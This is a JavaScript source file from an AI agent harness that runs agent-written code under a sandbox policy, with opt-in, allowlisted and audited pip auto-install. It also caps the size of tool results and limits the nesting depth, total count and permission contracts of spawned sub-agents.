    const modMatch = text.match(/No module named ['"]([^'"]+)['"]/);
    return {
      errorType: "import_error",
      hint: modMatch
        ? `Missing Python module "${modMatch[1]}". Will attempt auto-install.`
        : "Missing module. Check your imports.",
    };
  }

  // Syntax errors
  if (/SyntaxError|IndentationError|TabError/i.test(text)) {
    const lineMatch = text.match(/line (\d+)/i);
    return {
      errorType: "syntax_error",
      hint: lineMatch
        ? `Syntax error on line ${lineMatch[1]}. Check for typos, missing colons, or indentation.`
        : "Syntax error in code. Check for typos or missing brackets.",
    };
  }

  // Timeout
  if (/ETIMEDOUT|timed?\s*out/i.test(text) || exitCode === null) {
    return {
      errorType: "timeout",
      hint: "Script timed out. Consider increasing timeout or optimizing the code.",
    };
  }

  // Permission errors
  if (/EACCES|Permission denied|PermissionError/i.test(text)) {
    return {
      errorType: "permission_error",
      hint: "Permission denied. Try a different directory or run with appropriate permissions.",
    };
  }

  // Generic runtime error
  const lineMatch = text.match(/(?:line |:)(\d+)/);
  return {
    errorType: "runtime_error",
    hint: lineMatch
      ? `Runtime error near line ${lineMatch[1]}. Check the traceback above.`
      : "Runtime error. Check stderr for details.",
  };
}

/**
 * Validate a package name for pip install (reject shell metacharacters).
 * @param {string} name
 * @returns {boolean}
 */
export function isValidPackageName(name) {
  return /^[a-zA-Z0-9_][a-zA-Z0-9._-]*$/.test(name) && name.length <= 100;
}

/**
 * Execute code with auto pip-install, script persistence, and error classification.
 */
async function _executeRunCode(args, cwd) {
  const lang = args.language;
  const code = args.code;
  const timeoutSec = Math.min(Math.max(args.timeout || 60, 1), 300);
  // gap-analysis 2026-07-11 P0 "依赖安装与凭据": agent-generated scripts
  // default to the OS temp dir; only an explicit persist:true lands them in
  // the project (.chainlesschain/agent-scripts/).
  const persist = args.persist === true; // default false (temp dir)

  const extMap = { python: ".py", node: ".js", bash: ".sh" };
  const ext = extMap[lang];
  if (!ext) {
    return {
      error: `Unsupported language: ${lang}. Use python, node, or bash.`,
    };
  }

  // Every agent-generated interpreter process inherits the tighten-only union
  // of strict Plugin bin boundaries visible from this workspace. Discover and
  // pin it before creating a persistent directory, writing a temporary script,
  // or probing an interpreter so discovery failure cannot fall through to an
  // unbounded native spawn.
  let pluginBinSandboxPolicy = null;
  try {
    const pluginBin = await import("../lib/plugin-runtime/bin.js");
    pluginBinSandboxPolicy = collectWorkspacePluginBinSandboxPolicy(
      pluginBin,
      cwd,
    );
  } catch (error) {
    return {
      error: `[Plugin bin] ${error.message}`,
      policy: {
        decision: "deny",
        via: "plugin-bin-pinned-sandbox-policy",
        reason: error.code || "ERR_PLUGIN_BIN_SANDBOX_POLICY_DISCOVERY_FAILED",
      },
    };
  }
  const pluginBinSandboxOptions = pluginBinSandboxPolicy
    ? { sandboxPolicy: pluginBinSandboxPolicy }
    : {};

  // cli-anything's Python discovery probes candidate executables through its
  // own Broker call. That probe cannot inherit this run_code invocation's
  // pinned Plugin sandbox policy, so never launch it when strict boundaries
  // are required. A previously cached interpreter is safe to execute here
  // because the real script (and any pip/retry process) still goes through
  // runCodeProcess with the exact pinned policy below.
  let cachedPythonInterpreter = null;
  if (
    lang === "python" &&
    pluginBinSandboxPolicy?.requiredBoundaries?.length > 0
  ) {
    if (
      _cachedPython?.found === true &&
      typeof _cachedPython.command === "string" &&
      _cachedPython.command.trim()
    ) {
      cachedPythonInterpreter = _cachedPython.command;
    } else {
      throw createPythonInterpreterProbeSandboxFailure(pluginBinSandboxPolicy);
    }
  }

  // Determine script path
  let scriptPath;
  if (persist) {
    const scriptsDir = path.join(cwd, ".chainlesschain", "agent-scripts");
    if (!fs.existsSync(scriptsDir)) {
      fs.mkdirSync(scriptsDir, { recursive: true });
    }
    const timestamp = new Date()
      .toISOString()
      .replace(/[T:]/g, "-")
      .replace(/\.\d+Z$/, "");
    scriptPath = path.join(scriptsDir, `${timestamp}-${lang}${ext}`);
  } else {
    scriptPath = path.join(os.tmpdir(), `cc-agent-${Date.now()}${ext}`);
  }

  try {
    fs.writeFileSync(scriptPath, code, "utf8");

    // Determine interpreter
    let interpreter;
    if (lang === "python") {
      if (cachedPythonInterpreter) {
        interpreter = cachedPythonInterpreter;
      } else {
        const py = getCachedPython();
        interpreter = py.found ? py.command : "python";
      }
    } else if (lang === "node") {
      interpreter = "node";
    } else {
      interpreter = "bash";
    }

    const start = Date.now();
    let output;
    try {
      // Windows may resolve bash to Git Bash or WSL. Neither should receive a
      // native temp pathname as a shell token. Stdin preserves the script bytes
      // across both path dialects, without an extra shell or path conversion.
      const bashStdin = lang === "bash" && process.platform === "win32";
      output = runCodeProcess(
        interpreter,
        bashStdin ? ["-s", "--"] : [scriptPath],
        {
          cwd,
          ...(bashStdin ? { input: code } : {}),
          encoding: "utf8",
          timeout: timeoutSec * 1000,
          maxBuffer: 5 * 1024 * 1024,
          ...pluginBinSandboxOptions,
        },
      );
    } catch (err) {
      // Broker boundary errors carry the required/actual/missing guarantees and
      // backend attestation. Preserve that exact structured error for callers
      // instead of flattening it into run_code's generic runtime classifier.
      rethrowRunCodeSandboxFailure(err);
      const stderr = (err.stderr || "").toString();
      const message = err.message || "";
      const classified = classifyError(stderr, message, err.status, lang);

      // Auto-install missing Python packages
      if (lang === "python" && classified.errorType === "import_error") {
        const modMatch = stderr.match(/No module named ['"]([^'"]+)['"]/);
        if (modMatch) {
          // Use top-level package name (e.g. "foo.bar" → "foo")
          const packageName = modMatch[1].split(".")[0];

          if (!isValidPackageName(packageName)) {
            return {
              error: `Invalid package name: "${packageName}"`,
              ...classified,
              language: lang,
              ...(persist ? { scriptPath } : {}),
            };
          }

          // Auto-install is OPT-IN (settings runCode.autoInstall / env
          // CC_RUN_CODE_AUTO_INSTALL=1) with an optional package allowlist;
          // every attempt — including refused ones — is audited.
          const {
            resolveAutoInstallPolicy,
            isPackageAllowed,
            autoInstallDisabledHint,
            recordInstallAudit,
          } = await import("../lib/dependency-install-policy.js");
          const installPolicy = resolveAutoInstallPolicy({ cwd });
          if (!installPolicy.enabled) {
            recordInstallAudit({
              package: packageName,
              interpreter,
              cwd,
              outcome: "disabled",
            });
            return {
              error: boundedCommandOutput(stderr || message, 5000),
              stderr: boundedCommandOutput(stderr, 5000),
              exitCode: err.status ?? null,
              language: lang,
              ...classified,
              hint: autoInstallDisabledHint(packageName),
              ...(persist ? { scriptPath } : {}),
            };
          }
          if (!isPackageAllowed(packageName, installPolicy.allowlist)) {
            recordInstallAudit({
              package: packageName,
              interpreter,
              cwd,
              outcome: "blocked",
            });
            return {
              error: boundedCommandOutput(stderr || message, 5000),
              stderr: boundedCommandOutput(stderr, 5000),
              exitCode: err.status ?? null,
              language: lang,
              ...classified,
              hint: `Package "${packageName}" is not in runCode.installAllowlist — install it manually or add it to the allowlist.`,
              ...(persist ? { scriptPath } : {}),
            };
          }

          // Unified install-command audit (P0 sandbox slice): the same opt-in
          // trail (CC_INSTALL_AUDIT / settings installPolicy) that records
          // run_shell installs also records run_code auto-installs — one audit
          // file covers every "fetch and run third-party code" entry point.
          // Best-effort; default (policy off) writes nothing.
          let auditUnifiedInstall = () => {};
          try {
            const icp = await import("../lib/install-command-policy.js");
            const unified = icp.resolveInstallPolicy({});
            if (unified.audit) {
              const installCommand = `${interpreter} -m pip install ${packageName}`;
              const cls = icp.classifyInstallCommand(installCommand);
              auditUnifiedInstall = (outcome, detail) =>
                icp.recordInstallCommandAudit({
                  source: "run_code_auto_install",
                  command: installCommand,
                  outcome,
                  ...(detail ? { detail } : {}),
                  installs: cls.installs,
                  global: icp.hasGlobalInstall(cls),
                });
            }
          } catch {
            /* unified audit must never affect the install itself */
          }

          const autoInstallFailure = (installError) => {
            recordInstallAudit({
              package: packageName,
              interpreter,
              cwd,
              outcome: "failed",
              detail: (
                installError.stderr ||
                installError.message ||
                ""
              ).substring(0, 200),
            });
            auditUnifiedInstall(
              "failed",
              (installError.stderr || installError.message || "").substring(
                0,
                200,
              ),
            );
            return {
              error: boundedCommandOutput(stderr || message, 5000),
              stderr: boundedCommandOutput(stderr, 5000),
              exitCode: err.status ?? null,
              language: lang,
              ...classified,
              hint: `Failed to auto-install "${packageName}". ${(installError.stderr || installError.message || "").substring(0, 500)}`,
              ...(persist ? { scriptPath } : {}),
            };
          };

          // Attempt pip install
          try {
            runCodeProcess(
              interpreter,
              ["-m", "pip", "install", packageName],
              {
                cwd,
                encoding: "utf-8",
                timeout: 120000,
                maxBuffer: 2 * 1024 * 1024,
                stdio: ["pipe", "pipe", "pipe"],
                ...pluginBinSandboxOptions,
              },
              "run-code-install",
            );
          } catch (pipErr) {
            const failure = autoInstallFailure(pipErr);
            rethrowRunCodeSandboxFailure(pipErr);
            return failure;
          }
          recordInstallAudit({
            package: packageName,
            interpreter,
            cwd,
            outcome: "installed",
          });
          auditUnifiedInstall("installed");

          // Keep retry separate from the install catch: either Broker call can
          // carry an independently attested fail-closed boundary error, and
          // neither may be flattened into the legacy auto-install result.
          try {
            const retryStart = Date.now();
            const retryOutput = runCodeProcess(
              interpreter,
              [scriptPath],
              {
                cwd,
                encoding: "utf8",
                timeout: timeoutSec * 1000,
                maxBuffer: 5 * 1024 * 1024,
                ...pluginBinSandboxOptions,
              },
              "run-code-retry",
            );
            const retryDuration = Date.now() - retryStart;

            return Object.assign(boundedCodeOutput(retryOutput), {
              success: true,
              language: lang,
              duration: `${retryDuration}ms`,
              autoInstalled: [packageName],
              ...(persist ? { scriptPath } : {}),
            });
          } catch (retryErr) {
            rethrowRunCodeSandboxFailure(retryErr);
            const retryStderr = (retryErr.stderr || "").toString();
            const retryMessage = retryErr.message || "";
            const retryClassified = classifyError(
              retryStderr,
              retryMessage,
              retryErr.status,
              lang,
            );
            return {
              error: boundedCommandOutput(retryStderr || retryMessage, 5000),
              stderr: boundedCommandOutput(retryStderr, 5000),
              exitCode: retryErr.status ?? null,
              language: lang,
              ...retryClassified,
              hint: `Package "${packageName}" was installed, but the script retry failed.`,
              autoInstalled: [packageName],
              ...(persist ? { scriptPath } : {}),
            };
          }
        }
      }

      return {
        error: boundedCommandOutput(stderr || message, 5000),
        stderr: boundedCommandOutput(stderr, 5000),
        exitCode: err.status ?? null,
        language: lang,
        ...classified,
        ...(persist ? { scriptPath } : {}),
      };
    }

    const duration = Date.now() - start;
    return Object.assign(boundedCodeOutput(output), {
      success: true,
      language: lang,
      duration: `${duration}ms`,
      ...(persist ? { scriptPath } : {}),
    });
  } finally {
    // Only clean up if not persisting
    if (!persist) {
      try {
        fs.unlinkSync(scriptPath);
      } catch {
        // Cleanup best-effort
      }
    }
  }
}

// ─── spawn_sub_agent implementation ──────────────────────────────────────

/**
 * Max sub-agent nesting depth (Claude-Code 2.1.172 parity: sub-agents may
 * spawn their own sub-agents, capped at 5 levels so a runaway model cannot
 * recurse forever). Main loop = depth 0, its children = 1, …
 */
export const MAX_SUB_AGENT_DEPTH = 5;

/**
 * Max TOTAL sub-agents a single run may spawn across the whole tree. The depth
 * cap bounds how DEEP nesting goes (5), but not how WIDE: every level could fan
 * out many children, each with its own fresh iteration budget, so depth-cap
 * alone leaves total work ~budget^depth in a runaway/adversarial case. A shared
 * counter (threaded by reference through the tool context, like subAgentDepth)
 * gives a hard ceiling on the whole tree. Generous enough for legitimate
 * fan-out delegation; a model that blows past it is looping. Override per run
 * with `options.subAgentBudget`.
 */
export const MAX_SUB_AGENTS_PER_RUN = 32;

/**
 * Total character cap fed back to the model, including truncation metadata.
 * Complete JSON previews retain status and small fields while omitting large
 * leaves. CC_MAX_TOOL_RESULT_CHARS may only tighten the host ceiling.
 */
export const MAX_TOOL_RESULT_CHARS_HARD_LIMIT = 50000;

export function resolveMaxToolResultChars(configured) {
  const value = Number(configured);
  return Number.isFinite(value) && value > 0
    ? Math.min(MAX_TOOL_RESULT_CHARS_HARD_LIMIT, Math.max(1, Math.floor(value)))
    : MAX_TOOL_RESULT_CHARS_HARD_LIMIT;
}

export const MAX_TOOL_RESULT_CHARS = resolveMaxToolResultChars(
  process.env.CC_MAX_TOOL_RESULT_CHARS,
);

/**
 * Cap a serialized tool result without splitting JSON values. Plain prefixes
 * are allowed only when they cannot contain a truncated structured span.
 */
export function capToolResultString(serialized, max = MAX_TOOL_RESULT_CHARS) {
  const s = String(serialized ?? "");
  const effectiveMax = resolveMaxToolResultChars(max);
  return boundedToolResultText(s, effectiveMax);
}

/** Leave room for JSON escaping and execution metadata, including the hint. */
export function boundedCodeOutput(value) {
  const output = String(value ?? "");
  const budget = Math.max(0, MAX_TOOL_RESULT_CHARS - 4096);
  if (JSON.stringify(output).length <= budget) return { output };
  const preview = boundedCommandOutput(output, Math.max(1, budget));
  return registerHostToolOutput(
    {
      truncated: true,
      outputChars: output.length,
      returnedChars: preview.length,
      hint: "Output is incomplete. Do not rerun the same full-file print: filter/count locally and print a bounded summary with source line numbers, or use read_file with offset/limit for a missing section. Omitted text is not evidence of the entire file.",
      output: preview,
    },
    output,
  );
}

/** Avoid injecting the same file page twice while its original is still visible. */
export function toolResultForModel(tool, result, messages) {
  const serialized = capToolResultString(
    safeStringifyToolResult(safeHostToolResultForModel(tool, result)),
  );
  if (
    (tool === "run_code" || tool === "run_shell") &&
    !result?.error &&
    typeof result?.output === "string" &&
    result.output.length >= 8000
  ) {
    const callIds = new Set(
      messages.flatMap((message) =>
        (message.tool_calls || [])
          .filter((call) => call.function?.name === tool)
          .map((call) => call.id),
      ),
    );
    const previous = messages.find((message) => {
      if (message.role !== "tool" || !callIds.has(message.tool_call_id))
        return false;
      try {
        const prior = JSON.parse(message.content.split("\n\n[Budget ")[0]);
        return !prior.error && prior.output === result.output;
      } catch {
        return false;
      }
    });
    if (previous) {
      return capToolResultString(
        safeStringifyToolResult({
          ...result,
          output: undefined,
          outputOmitted: true,
          previousToolCallId: previous.tool_call_id,
          hint: "This command executed again and returned the same large output already visible in the referenced tool result. Reuse that output; filter/count locally or read a specific missing section instead of dumping it again. This does not establish that files or other command side effects are unchanged.",
        }),
      );
    }
  }
  if (
    tool !== "read_file" ||
    result?.error ||
    !result?.path ||
    !result.content ||
    result.subtreeInstructions?.length
  ) {
    return serialized;
  }
  const previous = messages.find((message) => {
    if (message.role !== "tool" || typeof message.content !== "string")
      return false;
    try {
      const prior = JSON.parse(message.content.split("\n\n[Budget ")[0]);
      return (
        prior.path === result.path &&
        prior.fileVersion === result.fileVersion &&
        prior.encoding === result.encoding &&
        prior.content === result.content &&
        prior.hashed === result.hashed &&
        JSON.stringify(prior.range) === JSON.stringify(result.range)
      );
    } catch {
      return false;
    }
  });
  if (!previous) return serialized;
  const continuationHint = result.nextRead
    ? "Use nextRead or search_files for another section."
    : "Use search_files or a targeted read if a detail is missing.";
  return JSON.stringify({
    path: result.path,
    alreadyRead: true,
    previousToolCallId: previous.tool_call_id,
    ...(result.fileVersion ? { fileVersion: result.fileVersion } : {}),
    ...(result.encoding ? { encoding: result.encoding } : {}),
    readAt: result.toolTelemetryRecord?.timestamp,
    ...(result.range ? { range: result.range } : {}),
    ...(result.nextRead ? { nextRead: result.nextRead } : {}),
    ...(result.readProgress?.nextReadPaused
      ? { readProgress: result.readProgress, hint: result.hint }
      : {
          hint:
            "This unchanged file page is already present in the earlier tool result. Use that content to continue the task. " +
            continuationHint +
            " Do not repeat this same read.",
        }),
  });
}

/**
 * Serialize a tool result for the transcript without ever throwing. A plain
 * `JSON.stringify` throws on a circular reference, a BigInt, or a value whose
 * `toJSON` throws — and that call sits OUTSIDE executeTool's try/catch, so one
 * odd tool result would crash the whole agent turn. The happy path is identical
 * to `JSON.stringify` (returns its value verbatim, including `undefined`, which
 * `capToolResultString` already normalizes); only a throw falls back to a
 * circular- and BigInt-safe pass, then a last-resort string form.
 */
export function safeStringifyToolResult(value) {
  try {
    return JSON.stringify(value);
  } catch {
    try {
      const seen = new WeakSet();
      return JSON.stringify(value, (_k, v) => {
        if (typeof v === "bigint") return v.toString();
        if (v && typeof v === "object") {
          if (seen.has(v)) return "[Circular]";
          seen.add(v);
        }
        return v;
      });
    } catch {
      try {
        return String(value);
      } catch {
        return "[unserializable tool result]";
      }
    }
  }
}

export function emitToolHookLifecycle({
  tool,
  args,
  result,
  error = null,
  sessionId = null,
  turnId = null,
  toolUseId = null,
  cwd = process.cwd(),
  emit = emitHooksV2Event,
}) {
  const failed = Boolean(error || result?.error);
  const base = {
    schema_version: 1,
    session_id: sessionId,
    turn_id: turnId,
    tool_use_id: toolUseId,
    tool_name: tool,
    duration_ms: Number(result?.toolTelemetryRecord?.durationMs || 0),
    cwd,
  };
  emit(failed ? "PostToolUseFailure" : "PostToolUse", {
    ...base,
    ...(failed
      ? {
          error_code:
            result?.error?.code ||
            result?.code ||
            (typeof error === "object" ? error?.code : null) ||
            "tool_error",
        }
      : {}),
  });
  if (!failed && GUARDED_FILE_MUTATION_TOOLS.has(tool)) {
    const changedPath =
      args?.path ||
      args?.filePath ||
      args?.file_path ||
      args?.targetPath ||
      args?.target_path ||
      null;
    emit("FileChanged", {
      ...base,
      path: changedPath == null ? null : String(changedPath),
      operation: tool,
    });
  }
  return failed;
}

export function emitToolBatchHookLifecycle({
  records = [],
  sessionId = null,
  turnId = null,
  cwd = process.cwd(),
  parallel = false,
  emit = emitHooksV2Event,
}) {
  if (!Array.isArray(records) || records.length === 0) return null;
  const failed = records.filter((record) => record?.failed === true).length;
  const payload = {
    schema_version: 1,
    session_id: sessionId,
    turn_id: turnId,
    cwd,
    parallel: parallel === true,
    total: records.length,
    succeeded: records.length - failed,
    failed,
    tool_names: records.map((record) => record?.tool || "(unknown)"),
    tool_use_ids: records.map((record) => record?.toolUseId || null),
  };
  emit("PostToolBatch", payload);
  return payload;
}

/**
 * Execute a spawn_sub_agent tool call.
 * Creates an isolated SubAgentContext, runs it, and returns only the summary.
 *
 * @param {object} args - { role, task, context?, tools? }
 * @param {object} ctx - { skillLoader, cwd, parentMessages, interaction, sessionId }
 * @returns {Promise<object>}
 */
/**
 * Remove and return every SETTLED background sub-agent entry from the run's
 * map. Called by agentLoop before each LLM call (deliver fresh results) and
 * after the end-of-run wait (deliver stragglers).
 */
function _takeSettledBackgroundSubAgents(map) {
  const done = [];
  for (const [id, entry] of map) {
    if (entry.settled) {
      done.push(entry);
      map.delete(id);
    }
  }
  return done;
}

/**
 * Render a settled background sub-agent's outcome as the user-role message
 * injected into the parent conversation (the only channel that reaches the
 * model between turns — there is no open tool_call to attach a result to).
 */
function _backgroundSubAgentResultText(entry) {
  const o = entry.outcome || {};
  const status = o.error ? "FAILED" : "completed";
  const summary =
    (o.result && o.result.summary) || o.error || "(no output from sub-agent)";
  const tools =
    o.result && Array.isArray(o.result.toolsUsed) && o.result.toolsUsed.length
      ? `\nTools used: ${o.result.toolsUsed.join(", ")}`
      : "";
  const feedback = entry.hookFeedback
    ? `\nHook feedback: ${entry.hookFeedback}`
    : "";
  return (
    `[Background sub-agent "${entry.role}" (${entry.id}) ${status}]\n` +
    `Task: ${entry.task}\n` +
    `Result:\n${summary}${tools}${feedback}`
  );
}

function _throwBackgroundSubAgentUsageFailure(entry) {
  const error = entry?.outcome?.fatalError;
  if (
    isEvolutionIngressFailure(error) ||
    isFormalBudgetError(error) ||
    error?.runtimeLedgerPersistence === true ||
    error?.workflowEffectOutcomeUnknown === true
  ) {
    throw error;
  }
}

function _throwSettledBackgroundUsageFailure(map) {
  if (!(map instanceof Map)) return;
  for (const entry of map.values()) {
    if (entry?.settled === true) {
      _throwBackgroundSubAgentUsageFailure(entry);
    }
  }
}

function _throwBackgroundUsageFailureState(state) {
  const error = state?.error;
  if (error?.runtimeLedgerPersistence === true) throw error;
}

async function _awaitBackgroundUsageSettlement(map, state) {
  _throwBackgroundUsageFailureState(state);
  if (map instanceof Map && map.size > 0) {
    await Promise.all([...map.values()].map((entry) => entry.promise));
  }
  _throwBackgroundUsageFailureState(state);
  _throwSettledBackgroundUsageFailure(map);
}

/**
 * Drain the run's attributed child-loop usage sink (spawn_sub_agent /
 * isolated run_skill — see toolContext.subAgentUsageSink), re-yielding each
 * record as a regular `token-usage` event that carries its `attribution`
 * frame. Consumers that ignore `attribution` see ordinary usage events;
 * attribution-aware consumers (REPL persistence, headless runner) can split
 * child spend from the main conversation's.
 */
function* _drainSubAgentUsage(sink) {
  while (Array.isArray(sink) && sink.length > 0) {
    const u = sink.shift();
    if (u?.type === "model-usage-unknown") {
      const boundary = {
        callId: u.callId,
        provider: u.provider ?? null,
        model: u.model ?? null,
        source: u.source || "subagent",
        attribution: u.attribution || null,
      };
      if (u.callId && u.boundaryNotified !== true) {
        yield { type: "model-usage-started", ...boundary };
      }
      yield {
        type: "model-usage-unknown",
        ...boundary,
        code: u.code || "provider_transport_outcome_unknown",
        ...(u.failure ? { failure: u.failure } : {}),
        ...(u.ledgerPersisted === true ? { ledgerPersisted: true } : {}),
      };
      continue;
    }
    if (u?.callId && u.boundaryNotified !== true) {
      yield {
        type: "model-usage-started",
        callId: u.callId,
        provider: u.provider ?? null,
        model: u.model ?? null,
        source: u.source || "subagent",
        attribution: u.attribution || null,
      };
    }
    yield {
      type: "token-usage",
      ...(u?.callId ? { callId: u.callId } : {}),
      provider: u?.provider ?? null,
      model: u?.model ?? null,
      usage: u?.usage || {},
      ...(u?.source
        ? { source: u.source }
        : u?.callId
          ? { source: "subagent" }
          : {}),
      attribution: u?.attribution || null,
      ...(u?.ledgerPersisted === true ? { ledgerPersisted: true } : {}),
    };
  }
}

/**
 * Build the bounded, deterministic parent-to-child handoff used when callers
 * do not supply explicit context. Keeping the same nine-field schema as
 * semantic compaction prevents decisions, tests, and unresolved side effects
 * from disappearing merely because work crosses a sub-agent boundary.
 */
export function buildSubAgentHandoffContext(messages) {
  if (!Array.isArray(messages)) return null;
  const canonicalMessages = projectCanonicalResumeMessages(messages);
  const hasContent = canonicalMessages.some((message) => {
    if (!message || !["user", "assistant", "tool"].includes(message.role)) {
      return false;
    }
    if (typeof message.content === "string") {
      return message.content.trim().length > 0;
    }
    return message.content != null;
  });
  if (!hasContent) return null;

  const handoff = buildExtractiveHandoff(canonicalMessages, {
    maxContentChars: 6000,
    maxItemsPerField: 6,
    maxItemChars: 500,
    maxFallbackSourceChars: 16000,
  });
  return `[Structured parent handoff v1]\n${formatStructuredHandoff(handoff)}`;
}

async function _executeSpawnSubAgent(args, ctx) {
  // Nesting cap: refuse before any context/registry work.
  const currentDepth = ctx.subAgentDepth || 0;
  if (currentDepth >= MAX_SUB_AGENT_DEPTH) {
    return {
      error: `spawn_sub_agent: max nesting depth (${MAX_SUB_AGENT_DEPTH}) reached — complete the task directly instead of delegating further.`,
    };
  }
  // Contract-aware recursion tightening: a parent's EFFECTIVE contract can only
  // LOWER the absolute hard caps (fail-closed, tighten-only). Evaluated before
  // the breadth counter increments so spawnedCount is this-spawn-exclusive.
  if (ctx.subAgentContract) {
    try {
      const { enforceRecursionLimits } =
        await import("../lib/subagent-contract.js");
      const recur = enforceRecursionLimits({
        depth: currentDepth,
        spawnedCount: ctx.subAgentBudget?.spawned || 0,
        contract: ctx.subAgentContract,
        hardDepthCap: MAX_SUB_AGENT_DEPTH,
        hardChildrenCap: ctx.subAgentBudget?.max ?? MAX_SUB_AGENTS_PER_RUN,
      });
      if (!recur.ok) return { error: `spawn_sub_agent: ${recur.reason}` };
    } catch (err) {
      return {
        error: `spawn_sub_agent: parent contract enforcement failed closed (${err.message}).`,
      };
    }
  }
  // Breadth cap: a shared counter (one object for the whole tree) bounds the
  // TOTAL sub-agents a run may spawn, so a wide fan-out can't blow up even
  // within the depth limit. Refuse + count BEFORE any work so the increment
  // can't be skipped by a later error.
  const subAgentBudget = ctx.subAgentBudget || null;
  if (subAgentBudget) {
    const max = Number.isFinite(subAgentBudget.max)
      ? subAgentBudget.max
      : MAX_SUB_AGENTS_PER_RUN;
    if ((subAgentBudget.spawned || 0) >= max) {
      return {
        error: `spawn_sub_agent: max sub-agents per run (${max}) reached — complete remaining work directly instead of delegating further.`,
      };
    }
    subAgentBudget.spawned = (subAgentBudget.spawned || 0) + 1;
  }
  let {
    role,
    task,
    context: inheritedContext,
    contextMode,
    tools: explicitTools,
    profile: profileName,
  } = args;
  // Compatibility bridge for callers that used the original overloaded
  // `context: fresh|fork` authority spelling. An explicit `contextMode` always
  // wins and makes `context` unambiguously prompt text.
  const legacyContextMode =
    contextMode == null &&
    (inheritedContext === "fresh" || inheritedContext === "fork")
      ? inheritedContext
      : null;
  if (legacyContextMode) inheritedContext = null;
  const requestedContextMode = contextMode ?? legacyContextMode;
  // Extended sub-agent contract (gap 2026-07-11 P1): per-spawn deny-list,
  // iteration cap and worktree isolation — spawn args win over the agent
  // file's frontmatter defaults.
  let disallowedTools = Array.isArray(args.disallowedTools)
    ? args.disallowedTools.filter(Boolean)
    : null;
  let subMaxTurns =
    Number.isFinite(Number(args.maxTurns)) && Number(args.maxTurns) > 0
      ? Math.floor(Number(args.maxTurns))
      : null;
  let subIsolation = args.isolation === "worktree" ? "worktree" : null;

  // Named subagent delegation (cc agents / .chainlesschain|.claude/agents/*.md):
  // load the agent's persona (its body = system prompt) + tool allow-list.
  // Explicit role/tools still win over the agent file's values.
  let mdProfile = null;
  let mdModel = null;
  let mdContract = null; // agent-file's normalized subagent contract (definition)
  let mdSparsePaths = null; // agent-file worktree sparse-checkout paths
  let mdSymlinkDirectories = null; // agent-file worktree dep-dir symlinks
  if (args.agent) {
    try {
      const { getAgent } = await import("../lib/agents.js");
      const md = getAgent(args.agent, ctx.cwd);
      if (!md) {
        return {
          error: `Unknown subagent "${args.agent}". List them with: cc agents list`,
        };
      }
      role = role || md.name;
      if (!explicitTools && Array.isArray(md.tools)) explicitTools = md.tools;
      if (!disallowedTools && Array.isArray(md.disallowedTools)) {
        disallowedTools = md.disallowedTools;
      }
      if (!subMaxTurns && md.maxTurns) subMaxTurns = md.maxTurns;
      if (!subIsolation && md.isolation === "worktree") {
        subIsolation = "worktree";
      }
      if (md.sparsePaths != null) mdSparsePaths = md.sparsePaths;
      if (md.symlinkDirectories != null) {
        mdSymlinkDirectories = md.symlinkDirectories;
      }
      if (md.model) mdModel = md.model;
      if (md.contract) mdContract = md.contract;
      if (md.systemPrompt) {
        mdProfile = { name: md.name, systemPrompt: md.systemPrompt };
      }
    } catch (err) {
      return {
        error: `Failed to load subagent "${args.agent}": ${err.message}`,
      };
    }
  }

  if (!task || (!role && !args.agent)) {
    return {
      error: "spawn_sub_agent requires 'task' and either 'role' or 'agent'",
    };
  }

  // Resolve a declarative profile before authority inheritance so its limits
  // participate in the same tighten-only contract as spawn arguments and
  // agent-file frontmatter.
  let profile = null;
  if (profileName) {
    try {
      const { getSubAgentProfile, loadSubAgentProfiles } =
        await import("../lib/sub-agent-profiles.js");
      loadSubAgentProfiles({ cwd: ctx.cwd });
      profile = getSubAgentProfile(profileName);
      if (!profile) {
        return {
          error: `Unknown sub-agent profile: "${profileName}". Use explorer|executor|design or a profile from .chainlesschain/agents/`,
        };
      }
      mdContract = {
        ...(mdContract || {}),
        permissionMode:
          profile.permissionMode && profile.permissionMode !== "default"
            ? profile.permissionMode
            : null,
        effort: profile.effort ?? mdContract?.effort ?? null,
        mcpServers: profile.allowedMcpServers,
        maxChildren: profile.maxChildren,
        budget: profile.budget,
      };
      if (profile.worktreePolicy === "required") subIsolation = "worktree";
      if (
        Number.isSafeInteger(profile.maxIterations) &&
        profile.maxIterations > 0
      )
        subMaxTurns = Math.min(
          subMaxTurns ?? profile.maxIterations,
          profile.maxIterations,
        );
    } catch (err) {
      return {
        error: `spawn_sub_agent: requested profile resolution failed closed (${err.message}).`,
      };
    }
  }

  // Resolve the child's EFFECTIVE subagent contract: spawnArgs > agent-file
  // definition (mdContract) > parent ceiling (ctx.subAgentContract). The safe,
  // tighten-only fields are consumed below (isolation fail-closed, budget,
  // effort, context inheritance); this child's contract becomes the ceiling for
  // ITS own nested spawns (threaded via SubAgentContext.subAgentContract).
  let effectiveContract = null;
  let explicitContextMode = null;
  let skillAllowlist = null;
  // MCP-server + hook allow-lists for child INHERITANCE. Default `[]` = inherit
  // NONE, which equals today's behavior (a spawned child gets zero MCP tools /
  // zero Pre-PostToolUse hooks). `context: fork` resolves these to `null` (all);
  // an explicit list subsets them. See filterInherited* below.
  let mcpAllow = [];
  let hookAllow = [];
  // Was the child's permission mode EXPLICITLY driven — a `permissionMode` in the
  // spawn args / agent file, OR a NON-"default" parent ceiling from the run
  // (`--permission-mode manual|acceptEdits|…`)? Only then do we attach an
  // ApprovalGate to the child (below), so a plain default spawn stays ungated
  // = byte-identical.
  let permModeDriven = false;
  try {
    const {
      resolveSubagentContract,
      normalizeSubagentContract,
      assertValidSubagentContract,
    } = await import("../lib/subagent-contract.js");
    // `context` predates the authority contract and remains arbitrary prompt
    // text except for the narrow legacy spelling handled above. Map the
    // separate contextMode field onto the contract's canonical `context` key.
    const authorityArgs = { ...args };
    delete authorityArgs.context;
    delete authorityArgs.contextMode;
    if (requestedContextMode != null) {
      authorityArgs.context = requestedContextMode;
    }
    if (profile) assertValidSubagentContract(mdContract);
    assertValidSubagentContract(authorityArgs);
    const spawnContract = normalizeSubagentContract(authorityArgs);
    explicitContextMode = spawnContract.context ?? mdContract?.context ?? null;
    effectiveContract = resolveSubagentContract({
      parent: ctx.subAgentContract || {},
      definition: mdContract,
      spawnArgs: spawnContract,
    });
    permModeDriven =
      spawnContract.permissionMode != null ||
      mdContract?.permissionMode != null ||
      (ctx.subAgentContract?.permissionMode != null &&
        ctx.subAgentContract.permissionMode !== "default");
    // Skill capability INTERSECT: restrict the child's skills ONLY when it was
    // explicitly driven — an explicit `skills` list (spawn args or agent file)
    // OR an explicit `context` mode. A fully-defaulted spawn stays unrestricted
    // (null) so the silent-`fresh`→[] default can never strip ALL skills from a
